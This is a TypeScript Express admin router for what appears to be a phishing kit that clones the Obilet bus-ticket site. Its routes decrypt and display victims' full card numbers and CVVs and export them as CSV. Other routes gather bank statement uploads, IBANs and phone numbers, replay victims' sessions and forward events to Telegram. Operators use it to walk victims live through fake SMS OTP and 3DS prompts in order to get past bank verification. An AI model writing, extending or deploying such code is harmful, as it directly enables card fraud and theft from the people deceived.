import { Router } from 'express';
import { format, maskCardNumber, messages, STEP_LABELS_TR, trDateTime, trCurrency, type Step } from '@obilet/shared';
import { prisma } from '../db';
import { config } from '../config';
import { loginLimiter, sensitiveLimiter } from '../services/ratelimit';
import {
  ADMIN_COOKIE,
  authenticate,
  adminCookieOptions,
  requireAdmin,
  signAdminToken,
  type AdminRequest,
} from '../services/adminAuth';
import { decryptSecret } from '../services/crypto';
import { generateAndStoreOtp, completeOrder } from './visitor';
import { readDraft, setStep, addEvent } from '../services/session';
import { fanout, toSessionDto, adminSessionDto, sendToVisitor, clientCount } from '../services/realtime';
import { telegramStatus } from '../services/telegram';
import { CHANNELS, readRrweb, rrwebKey, redis } from '../redis';
import {
  notifyDone,
  notifyFailed,
  notifyKilled,
  enqueueMessage,
  ensureTopic,
  retryTelegramMessage,
  sendTestMessage,
  type TgAction,
} from '../services/telegram';
import { maskIp } from '../services/geo';
import { readImportFile } from './upload';

export const adminRouter = Router();

/* ------------------------------------------------------------------ */
/* auth                                                                */
/* ------------------------------------------------------------------ */

adminRouter.post('/login', loginLimiter, async (req, res) => {
  const email = String(req.body?.email ?? '');
  const password = String(req.body?.password ?? '');
  const totp = String(req.body?.totp ?? '');
  if (!email || !password || !totp) {
    res.status(400).json({ error: 'validation', message: messages.admin.loginFailed });
    return;
  }
  const result = await authenticate(email, password, totp);
  if (!result.ok) {
    res.status(401).json({
      error: result.reason,
      message: result.reason === 'totp' ? messages.admin.totpInvalid : messages.admin.loginFailed,
    });
    return;
  }
  const token = signAdminToken(result.user);
  res.cookie(ADMIN_COOKIE, token, adminCookieOptions());
  await prisma.event.create({
    data: {
      sessionId: (await prisma.session.findFirst({ select: { id: true } }))?.id ?? '',
      type: 'admin_login',
      payload: { email: result.user.email },
    },
  }).catch(() => undefined);
  res.json({ user: result.user });
});

adminRouter.post('/logout', (_req, res) => {
  res.clearCookie(ADMIN_COOKIE, { path: '/' });
  res.json({ ok: true });
});

adminRouter.get('/me', requireAdmin, (req: AdminRequest, res) => {
  res.json({ user: req.admin });
});

/* ------------------------------------------------------------------ */
/* dashboard                                                           */
/* ------------------------------------------------------------------ */

adminRouter.get('/dashboard', requireAdmin, async (_req, res) => {
  const startOfDay = new Date();
  startOfDay.setHours(0, 0, 0, 0);

  const [onlineNow, sessionsToday, cardsCaptured, smsSent, threeDsReached, conversions, cardEvents] = await Promise.all([
    prisma.session.count({ where: { isOnline: true, lastSeenAt: { gte: new Date(Date.now() - 10000) } } }),
    prisma.session.count({ where: { createdAt: { gte: startOfDay } } }),
    prisma.card.count({ where: { createdAt: { gte: startOfDay } } }),
    prisma.smsLog.count({ where: { direction: 'OUT', createdAt: { gte: startOfDay } } }),
    prisma.session.count({ where: { step: 'THREEDS' } }),
    prisma.order.count({ where: { status: 'APPROVED', createdAt: { gte: startOfDay } } }),
    prisma.event.findMany({
      where: { type: 'card_submitted' },
      select: { sessionId: true, ts: true },
      orderBy: { ts: 'desc' },
      take: 200,
    }),
  ]);

  const sessionFirstSeen = new Map<string, number>();
  const sessionIds = [...new Set(cardEvents.map((e) => e.sessionId))];
  if (sessionIds.length > 0) {
    const rows = await prisma.session.findMany({
      where: { id: { in: sessionIds } },
      select: { id: true, createdAt: true },
    });
    for (const row of rows) sessionFirstSeen.set(row.id, row.createdAt.getTime());
  }
  const deltas = cardEvents
    .map((e) => {
      const start = sessionFirstSeen.get(e.sessionId);
      return start ? e.ts.getTime() - start : null;
    })
    .filter((v): v is number => v !== null && v >= 0);
  const avgTimeToCardMs = deltas.length > 0 ? Math.round(deltas.reduce((a, b) => a + b, 0) / deltas.length) : 0;

  const feed = await prisma.event.findMany({
    orderBy: { ts: 'desc' },
    take: 20,
    include: { session: { select: { id: true, device: true, geo: true, ip: true } } },
  });

  res.json({
    counters: {
      onlineNow,
      sessionsToday,
      cardsCaptured,
      smsSent,
      threeDsReached,
      conversions,
      avgTimeToCardMs,
    },
    feed: feed.map((e) => ({
      id: e.id,
      sessionId: e.sessionId,
      type: e.type,
      payload: e.payload,
      ts: e.ts.toISOString(),
      device: e.session?.device ?? null,
      geo: e.session?.geo ?? null,
      ip: e.session?.ip ?? null,
    })),
    telegram: telegramStatus(),
    connections: clientCount(),
  });
});

/* ------------------------------------------------------------------ */
/* sessions                                                            */
/* ------------------------------------------------------------------ */

adminRouter.get('/sessions', requireAdmin, async (req, res) => {
  const limit = Math.min(Number(req.query.limit ?? 100), 300);
  const cursor = typeof req.query.cursor === 'string' ? req.query.cursor : null;
  const step = typeof req.query.step === 'string' && req.query.step ? req.query.step : null;
  const country = typeof req.query.country === 'string' && req.query.country ? req.query.country : null;
  const device = typeof req.query.device === 'string' && req.query.device ? req.query.device : null;
  const online = req.query.online === '1';
  const hasCard = req.query.hasCard === '1';

  const rows = await prisma.session.findMany({
    where: {
      ...(step ? { step: step as Step } : {}),
      ...(country ? { country } : {}),
      ...(device ? { device } : {}),
      ...(online ? { isOnline: true, lastSeenAt: { gte: new Date(Date.now() - 10000) } } : {}),
      ...(hasCard ? { cards: { some: {} } } : {}),
    },
    orderBy: { createdAt: 'desc' },
    take: limit + 1,
    ...(cursor ? { cursor: { id: cursor }, skip: 1 } : {}),
    include: {
      _count: { select: { cards: true, bankImports: true } },
      cards: { orderBy: { createdAt: 'desc' }, take: 1, select: { last4: true, brand: true } },
      bankImports: { orderBy: { createdAt: 'desc' }, take: 1, select: { bank: true } },
    },
  });

  const next = rows.length > limit ? rows[limit].id : null;
  const data = rows.slice(0, limit).map((row) => ({
    ...adminSessionDto(row, { hasCard: row._count.cards > 0, hasImport: row._count.bankImports > 0 }),
    ipMasked: maskIp(row.ip),
    cardMasked: row.cards[0] ? `•••• ${row.cards[0].last4}` : null,
    cardBrand: row.cards[0]?.brand ?? null,
    importBank: row.bankImports[0]?.bank ?? null,
  }));

  res.json({ sessions: data, next });
});

adminRouter.get('/sessions/:id', requireAdmin, async (req, res) => {
  const session = await prisma.session.findUnique({ where: { id: req.params.id } });
  if (!session) {
    res.status(404).json({ error: 'not_found', message: messages.admin.error.notFound });
    return;
  }
  const [cards, imports, events, notes, sms, orders, cardCount, importCount] = await Promise.all([
    prisma.card.findMany({ where: { sessionId: session.id }, orderBy: { createdAt: 'desc' } }),
    prisma.bankImport.findMany({ where: { sessionId: session.id }, orderBy: { createdAt: 'desc' } }),
    prisma.event.findMany({ where: { sessionId: session.id }, orderBy: { ts: 'desc' }, take: 300 }),
    prisma.note.findMany({ where: { sessionId: session.id }, orderBy: { createdAt: 'desc' } }),
    prisma.smsLog.findMany({ where: { sessionId: session.id }, orderBy: { createdAt: 'desc' }, take: 50 }),
    prisma.order.findMany({ where: { sessionId: session.id }, orderBy: { createdAt: 'desc' } }),
    prisma.card.count({ where: { sessionId: session.id } }),
    prisma.bankImport.count({ where: { sessionId: session.id } }),
  ]);

  const rrweb = await readRrweb(session.id);

  res.json({
    session: { ...adminSessionDto(session, { hasCard: cardCount > 0, hasImport: importCount > 0 }), ipMasked: maskIp(session.ip) },
    draft: readDraft(session),
    cards: cards.map((c) => ({
      id: c.id,
      number: decryptOrEmpty(c.numberEnc),
      numberMasked: maskCardNumber(decryptOrEmpty(c.numberEnc)),
      brand: c.brand,
      bank: c.bank,
      holder: c.holder,
      expiry: c.expiry,
      cvv: decryptOrEmpty(c.cvvEnc),
      luhnOk: c.luhnOk,
      status: c.status,
      flagged: c.flagged,
      createdAt: c.createdAt.toISOString(),
    })),
    imports: imports.map((i) => ({
      id: i.id,
      bank: i.bank,
      fileName: i.fileName,
      fileSize: i.fileSize,
      fileType: i.fileType,
      fileSha256: i.fileSha256,
      hasFile: Boolean(i.filePath),
      pasteText: i.pasteText,
      iban4: i.iban4,
      card4: i.card4,
      phone: i.phone,
      durationMs: i.durationMs,
      rows: i.rows,
      createdAt: i.createdAt.toISOString(),
    })),
    events: events.map((e) => ({
      id: e.id,
      type: e.type,
      payload: e.payload,
      ts: e.ts.toISOString(),
    })),
    notes: notes.map((n) => ({ id: n.id, adminName: n.adminName, body: n.body, createdAt: n.createdAt.toISOString() })),
    sms: sms.map((s) => ({
      id: s.id,
      direction: s.direction,
      phone: s.phone,
      text: s.text,
      attempt: s.attempt,
      verdict: s.verdict,
      status: s.status,
      createdAt: s.createdAt.toISOString(),
    })),
    orders: orders.map((o) => ({
      id: o.id,
      pnr: o.pnr,
      status: o.status,
      amount: Number(o.amount),
      seats: o.seats,
      createdAt: o.createdAt.toISOString(),
    })),
    replay: rrweb,
  });
});

function decryptOrEmpty(enc: string): string {
  try {
    return decryptSecret(enc);
  } catch {
    return '';
  }
}

/* ------------------------------------------------------------------ */
/* session actions                                                     */
/* ------------------------------------------------------------------ */

adminRouter.post('/sessions/:id/step', requireAdmin, async (req: AdminRequest, res) => {
  const step = String(req.body?.step ?? '') as Step;
  const session = await prisma.session.findUnique({ where: { id: req.params.id } });
  if (!session) {
    res.status(404).json({ error: 'not_found', message: messages.admin.error.notFound });
    return;
  }
  const updated = await setStep(session.id, step, `admin:${req.admin!.name}`);
  sendToVisitor(session.id, { t: 'command', sessionId: session.id, command: { kind: 'step', step } });
  await fanout(CHANNELS.sessionUpdate, toSessionDto(updated));
  res.json({ ok: true, session: toSessionDto(updated) });
});

adminRouter.post('/sessions/:id/sms', requireAdmin, async (req: AdminRequest, res) => {
  const session = await prisma.session.findUnique({ where: { id: req.params.id } });
  if (!session) {
    res.status(404).json({ error: 'not_found', message: messages.admin.error.notFound });
    return;
  }
  const text = String(req.body?.text ?? '').slice(0, 900);
  const attempt = session.step === 'SMS1' ? 2 : 1;
  const code = await generateAndStoreOtp(session.id, attempt);
  const body = text || `Obilet doğrulama kodunuz: ${code}`;
  await prisma.smsLog.create({
    data: {
      sessionId: session.id,
      direction: 'OUT',
      phone: (readDraft(session).passengers as { phone?: string } | null)?.phone ?? '',
      text: body,
      attempt,
      code,
      status: 'SENT',
      sentAt: new Date(),
    },
  });
  const target: Step = attempt === 2 ? 'SMS2' : 'SMS1';
  const updated = await setStep(session.id, target, `admin-sms:${req.admin!.name}`, {
    attempts: attempt,
  });
  sendToVisitor(session.id, {
    t: 'command',
    sessionId: session.id,
    command: { kind: 'sms-sent', attempt: attempt === 2 ? 2 : 1, text: body },
  });
  await fanout(CHANNELS.sessionUpdate, toSessionDto(updated));
  res.json({ ok: true, step: target, code });
});

adminRouter.post('/sessions/:id/verdict', requireAdmin, async (req: AdminRequest, res) => {
  const session = await prisma.session.findUnique({ where: { id: req.params.id } });
  if (!session) {
    res.status(404).json({ error: 'not_found', message: messages.admin.error.notFound });
    return;
  }
  const attempt = Number(req.body?.attempt ?? (session.step === 'SMS2' ? 2 : 1)) === 2 ? 2 : 1;
  const verdict = String(req.body?.verdict ?? '') === 'ok' ? 'ok' : 'bad';

  await prisma.smsLog.create({
    data: {
      sessionId: session.id,
      direction: 'IN',
      phone: '',
      text: `verdict:${verdict}`,
      attempt,
      verdict: verdict === 'ok' ? 'OK' : 'BAD',
      status: 'SENT',
      sentAt: new Date(),
    },
  });

  if (verdict === 'ok') {
    const next: Step = attempt === 1 ? 'SMS2' : 'THREEDS';
    const updated = await setStep(session.id, next, `verdict-ok:${req.admin!.name}`, { attempts: attempt });
    await addEvent(session.id, 'otp_verdict', { attempt, verdict });
    sendToVisitor(session.id, { t: 'command', sessionId: session.id, command: { kind: 'verdict', attempt, verdict: 'ok', remaining: 0 } });
    await fanout(CHANNELS.sessionUpdate, toSessionDto(updated));
    res.json({ ok: true, step: next });
    return;
  }

  const remaining = Math.max(0, config.maxSmsAttempts - attempt);
  if (remaining === 0) {
    const updated = await setStep(session.id, 'PAYMENT', `verdict-bad-final:${req.admin!.name}`, { attempts: attempt + 1 });
    await addEvent(session.id, 'otp_verdict', { attempt, verdict, exhausted: true });
    sendToVisitor(session.id, { t: 'command', sessionId: session.id, command: { kind: 'bad-card' } });
    await fanout(CHANNELS.sessionUpdate, toSessionDto(updated));
    res.json({ ok: true, step: 'PAYMENT', exhausted: true });
    return;
  }

  sendToVisitor(session.id, { t: 'command', sessionId: session.id, command: { kind: 'verdict', attempt, verdict: 'bad', remaining } });
  await addEvent(session.id, 'otp_verdict', { attempt, verdict, remaining });
  res.json({ ok: true, step: session.step, remaining });
});

adminRouter.post('/sessions/:id/action', requireAdmin, async (req: AdminRequest, res) => {
  const action = String(req.body?.action ?? '');
  const session = await prisma.session.findUnique({ where: { id: req.params.id } });
  if (!session) {
    res.status(404).json({ error: 'not_found', message: messages.admin.error.notFound });
    return;
  }
  const operator = req.admin!.name;

  if (action === 'approve') {
    await completeOrder(session, true);
    const updated = await setStep(session.id, 'DONE', `admin-approve:${operator}`);
    sendToVisitor(session.id, { t: 'command', sessionId: session.id, command: { kind: 'approve' } });
    await notifyDone(updated, operator);
    await fanout(CHANNELS.sessionUpdate, toSessionDto(updated));
    res.json({ ok: true, step: 'DONE' });
    return;
  }
  if (action === 'reject') {
    await completeOrder(session, false);
    const updated = await setStep(session.id, 'FAILED', `admin-reject:${operator}`);
    sendToVisitor(session.id, { t: 'command', sessionId: session.id, command: { kind: 'reject' } });
    await notifyFailed(updated, operator);
    await fanout(CHANNELS.sessionUpdate, toSessionDto(updated));
    res.json({ ok: true, step: 'FAILED' });
    return;
  }
  if (action === 'kill') {
    const updated = await setStep(session.id, 'ABANDONED', `admin-kill:${operator}`, { isOnline: false });
    sendToVisitor(session.id, { t: 'command', sessionId: session.id, command: { kind: 'kill' } });
    await notifyKilled(updated, operator);
    await fanout(CHANNELS.sessionUpdate, toSessionDto(updated));
    res.json({ ok: true, step: 'ABANDONED' });
    return;
  }
  if (action === 'bad-card') {
    const updated = await setStep(session.id, 'PAYMENT', `admin-bad-card:${operator}`, { attempts: 0 });
    sendToVisitor(session.id, { t: 'command', sessionId: session.id, command: { kind: 'bad-card' } });
    await fanout(CHANNELS.presence, { sessionId: session.id, online: true, ts: new Date().toISOString() });
    await fanout(CHANNELS.sessionUpdate, toSessionDto(updated));
    res.json({ ok: true, step: 'PAYMENT' });
    return;
  }
  if (action === 'continue') {
    const updated = await setStep(session.id, 'SMS1', `admin-continue:${operator}`);
    sendToVisitor(session.id, { t: 'command', sessionId: session.id, command: { kind: 'step', step: 'SMS1' } });
    await fanout(CHANNELS.sessionUpdate, toSessionDto(updated));
    res.json({ ok: true, step: 'SMS1' });
    return;
  }

  res.status(400).json({ error: 'invalid_action', message: messages.admin.error.generic });
});

adminRouter.post('/sessions/:id/notes', requireAdmin, async (req: AdminRequest, res) => {
  const body = String(req.body?.body ?? '').trim().slice(0, 2000);
  if (!body) {
    res.status(400).json({ error: 'validation', message: messages.admin.error.generic });
    return;
  }
  const note = await prisma.note.create({
    data: { sessionId: req.params.id, adminName: req.admin!.name, body },
  });
  await addEvent(req.params.id, 'note', { adminName: req.admin!.name });
  res.json({ note: { id: note.id, adminName: note.adminName, body: note.body, createdAt: note.createdAt.toISOString() } });
});

adminRouter.post('/sessions/:id/flag-card', requireAdmin, async (req, res) => {
  const flagged = Boolean(req.body?.flagged);
  const card = await prisma.card.findFirst({
    where: { sessionId: req.params.id },
    orderBy: { createdAt: 'desc' },
  });
  if (!card) {
    res.status(404).json({ error: 'not_found', message: messages.admin.sessions.noCard });
    return;
  }
  await prisma.card.update({ where: { id: card.id }, data: { flagged } });
  await prisma.session.update({ where: { id: req.params.id }, data: { cardFlagged: flagged } });
  res.json({ ok: true, flagged });
});

adminRouter.get('/sessions/:id/replay', requireAdmin, async (req, res) => {
  const events = await readRrweb(req.params.id);
  res.json({ events });
});

/* ------------------------------------------------------------------ */
/* cards                                                               */
/* ------------------------------------------------------------------ */

adminRouter.get('/cards', requireAdmin, async (req, res) => {
  const limit = Math.min(Number(req.query.limit ?? 200), 500);
  const rows = await prisma.card.findMany({
    orderBy: { createdAt: 'desc' },
    take: limit,
    include: { session: { select: { id: true, step: true, ip: true, geo: true, ua: true, slug: true } } },
  });
  const statusMap: Record<string, string> = {
    CARD: 'CARD',
    SMS1: 'SMS1',
    SMS2: 'SMS2',
    THREEDS: '3DS',
    APPROVED: 'APPROVED',
    REJECTED: 'REJECTED',
  };
  res.json({
    cards: rows.map((c) => ({
      id: c.id,
      sessionId: c.sessionId,
      sessionSlug: c.session.slug,
      number: decryptOrEmpty(c.numberEnc),
      numberMasked: maskCardNumber(decryptOrEmpty(c.numberEnc)),
      brand: c.brand,
      bank: c.bank,
      luhnOk: c.luhnOk,
      holder: c.holder,
      expiry: c.expiry,
      cvv: decryptOrEmpty(c.cvvEnc),
      flagged: c.flagged,
      sessionStep: c.session.step,
      ip: c.session.ip,
      geo: c.session.geo,
      ua: c.session.ua,
      createdAt: c.createdAt.toISOString(),
      status: statusMap[c.status] ?? c.status,
    })),
  });
});

adminRouter.get('/cards/export.csv', requireAdmin, async (_req, res) => {
  const rows = await prisma.card.findMany({
    orderBy: { createdAt: 'desc' },
    include: { session: { select: { ip: true, geo: true, ua: true, step: true } } },
  });
  const header = ['id', 'session', 'number', 'brand', 'bank', 'holder', 'expiry', 'cvv', 'luhn', 'status', 'ip', 'geo', 'created'];
  const csv = [
    header.join(','),
    ...rows.map((c) =>
      [
        c.id,
        c.sessionId,
        decryptOrEmpty(c.numberEnc),
        c.brand,
        c.bank,
        `"${c.holder.replace(/"/g, '""')}"`,
        c.expiry,
        decryptOrEmpty(c.cvvEnc),
        c.luhnOk ? 'ok' : 'bad',
        c.status,
        c.session.ip,
        `"${(c.session.geo ?? '').replace(/"/g, '""')}"`,
        c.createdAt.toISOString(),
      ].join(','),
    ),
  ].join('\n');
  res.setHeader('content-type', 'text/csv; charset=utf-8');
  res.setHeader('content-disposition', 'attachment; filename="kartlar.csv"');
  res.send('\uFEFF' + csv);
});

/* ------------------------------------------------------------------ */
/* bank imports                                                        */
/* ------------------------------------------------------------------ */

adminRouter.get('/imports', requireAdmin, async (_req, res) => {
  const rows = await prisma.bankImport.findMany({
    orderBy: { createdAt: 'desc' },
    take: 300,
    include: { session: { select: { slug: true, ip: true, geo: true } } },
  });
  res.json({
    imports: rows.map((i) => ({
      id: i.id,
      sessionId: i.sessionId,
      sessionSlug: i.session.slug,
      bank: i.bank,
      fileName: i.fileName,
      fileSize: i.fileSize,
      fileType: i.fileType,
      fileSha256: i.fileSha256,
      hasFile: Boolean(i.filePath),
      pasteText: i.pasteText,
      iban4: i.iban4,
      card4: i.card4,
      phone: i.phone,
      durationMs: i.durationMs,
      rows: i.rows,
      ip: i.session.ip,
      geo: i.session.geo,
      createdAt: i.createdAt.toISOString(),
    })),
  });
});

adminRouter.get('/imports/:id/file', requireAdmin, async (req, res) => {
  const row = await prisma.bankImport.findUnique({ where: { id: req.params.id } });
  if (!row || !row.filePath) {
    res.status(404).json({ error: 'not_found', message: messages.admin.imports.empty });
    return;
  }
  const buf = await readImportFile(row.filePath);
  res.setHeader('content-type', row.fileType || 'application/octet-stream');
  res.setHeader('content-disposition', `attachment; filename="${(row.fileName ?? 'hareketler').replace(/"/g, '')}"`);
  res.send(buf);
});

/* ------------------------------------------------------------------ */
/* sms + telegram logs                                                 */
/* ------------------------------------------------------------------ */

adminRouter.get('/sms', requireAdmin, async (_req, res) => {
  const rows = await prisma.smsLog.findMany({
    orderBy: { createdAt: 'desc' },
    take: 300,
    include: { session: { select: { slug: true } } },
  });
  res.json({
    sms: rows.map((s) => ({
      id: s.id,
      sessionId: s.sessionId,
      sessionSlug: s.session.slug,
      direction: s.direction,
      phone: s.phone,
      text: s.text,
      attempt: s.attempt,
      verdict: s.verdict,
      status: s.status,
      error: s.error,
      createdAt: s.createdAt.toISOString(),
    })),
  });
});

adminRouter.get('/telegram', requireAdmin, async (_req, res) => {
  const rows = await prisma.telegramMessage.findMany({
    orderBy: { createdAt: 'desc' },
    take: 300,
  });
  res.json({
    messages: rows.map((m) => ({
      id: m.id,
      sessionId: m.sessionId,
      direction: m.direction,
      chatId: m.chatId,
      topicId: m.topicId,
      text: m.text,
      button: m.button,
      status: m.status,
      error: m.error,
      createdAt: m.createdAt.toISOString(),
      sentAt: m.sentAt?.toISOString() ?? null,
    })),
  });
});

adminRouter.post('/telegram/:id/retry', requireAdmin, async (req, res) => {
  const ok = await retryTelegramMessage(req.params.id);
  res.json({ ok });
});

adminRouter.post('/telegram/test', requireAdmin, async (_req, res) => {
  const ok = await sendTestMessage();
  res.json({ ok, message: ok ? messages.admin.settings.testSent : messages.admin.telegramLog.failed });
});

/* ------------------------------------------------------------------ */
/* trips                                                               */
/* ------------------------------------------------------------------ */

adminRouter.get('/trips', requireAdmin, async (req, res) => {
  const date = typeof req.query.date === 'string' && req.query.date ? req.query.date : null;
  const operatorId = typeof req.query.operator === 'string' && req.query.operator ? req.query.operator : null;
  const rows = await prisma.trip.findMany({
    where: {
      ...(operatorId ? { operatorId } : {}),
      ...(date
        ? {
            departureAt: {
              gte: new Date(`${date}T00:00:00+03:00`),
              lte: new Date(`${date}T23:59:59+03:00`),
            },
          }
        : {}),
    },
    orderBy: { departureAt: 'asc' },
    take: 400,
    include: { operator: true, origin: true, destination: true },
  });
  res.json({
    trips: rows.map((t) => ({
      id: t.id,
      operator: t.operator.name,
      operatorLogo: t.operator.logo,
      origin: t.origin.name,
      destination: t.destination.name,
      departureAt: t.departureAt.toISOString(),
      arrivalAt: t.arrivalAt.toISOString(),
      price: Number(t.price),
      totalSeats: t.totalSeats,
      availableSeats: t.availableSeats,
      layout: t.operator.layout,
      source: t.source,
    })),
  });
});

/* ------------------------------------------------------------------ */
/* settings                                                            */
/* ------------------------------------------------------------------ */

adminRouter.get('/settings', requireAdmin, async (_req, res) => {
  const rows = await prisma.setting.findMany();
  const map = Object.fromEntries(rows.map((r) => [r.key, r.value]));
  res.json({
    settings: map,
    telegram: {
      enabled: telegramStatus().enabled,
      chatId: config.telegram.chatId ? config.telegram.chatId.slice(0, 6) + '…' : '',
      queue: telegramStatus().queue,
    },
  });
});

adminRouter.post('/settings', requireAdmin, async (req, res) => {
  const patch = (req.body?.settings ?? {}) as Record<string, string>;
  for (const [key, value] of Object.entries(patch)) {
    await prisma.setting.upsert({
      where: { key },
      update: { value: String(value).slice(0, 500) },
      create: { key, value: String(value).slice(0, 500) },
    });
  }
  res.json({ ok: true, message: messages.admin.settings.saved });
});

/* ------------------------------------------------------------------ */
/* telegram-driven actions from the admin panel                        */
/* ------------------------------------------------------------------ */

adminRouter.post('/sessions/:id/telegram-action', requireAdmin, async (req: AdminRequest, res) => {
  const action = String(req.body?.action ?? '') as TgAction;
  const session = await prisma.session.findUnique({ where: { id: req.params.id } });
  if (!session) {
    res.status(404).json({ error: 'not_found', message: messages.admin.error.notFound });
    return;
  }
  const threadId = session.telegramTopicId ?? (await ensureTopic(session));
  await enqueueMessage({
    sessionId: session.id,
    text: `⚙️ <b>Panelden işlem</b>\nOturum: <code>${session.id}</code>\nİşlem: ${action}\nOperatör: ${req.admin!.name}`,
    threadId,
  });
  res.json({ ok: true });
});

/* ------------------------------------------------------------------ */
/* SSE-ish polling helper for the header connection badge              */
/* ------------------------------------------------------------------ */

adminRouter.get('/health', requireAdmin, async (_req, res) => {
  const [sessions, cards, imports] = await Promise.all([
    prisma.session.count(),
    prisma.card.count(),
    prisma.bankImport.count(),
  ]);
  res.json({
    ok: true,
    sessions,
    cards,
    imports,
    connections: clientCount(),
    telegram: telegramStatus(),
    now: new Date().toISOString(),
    labels: STEP_LABELS_TR,
    sampleAmount: trCurrency(1249.9),
    sampleTime: trDateTime(new Date()),
    sampleFormat: format(messages.telegram.topic, { id: 'abc123', city: 'Ankara', device: 'Mobil' }),
    redisRrwebKeys: (await redis.keys(rrwebKey('*'))).length,
  });
});
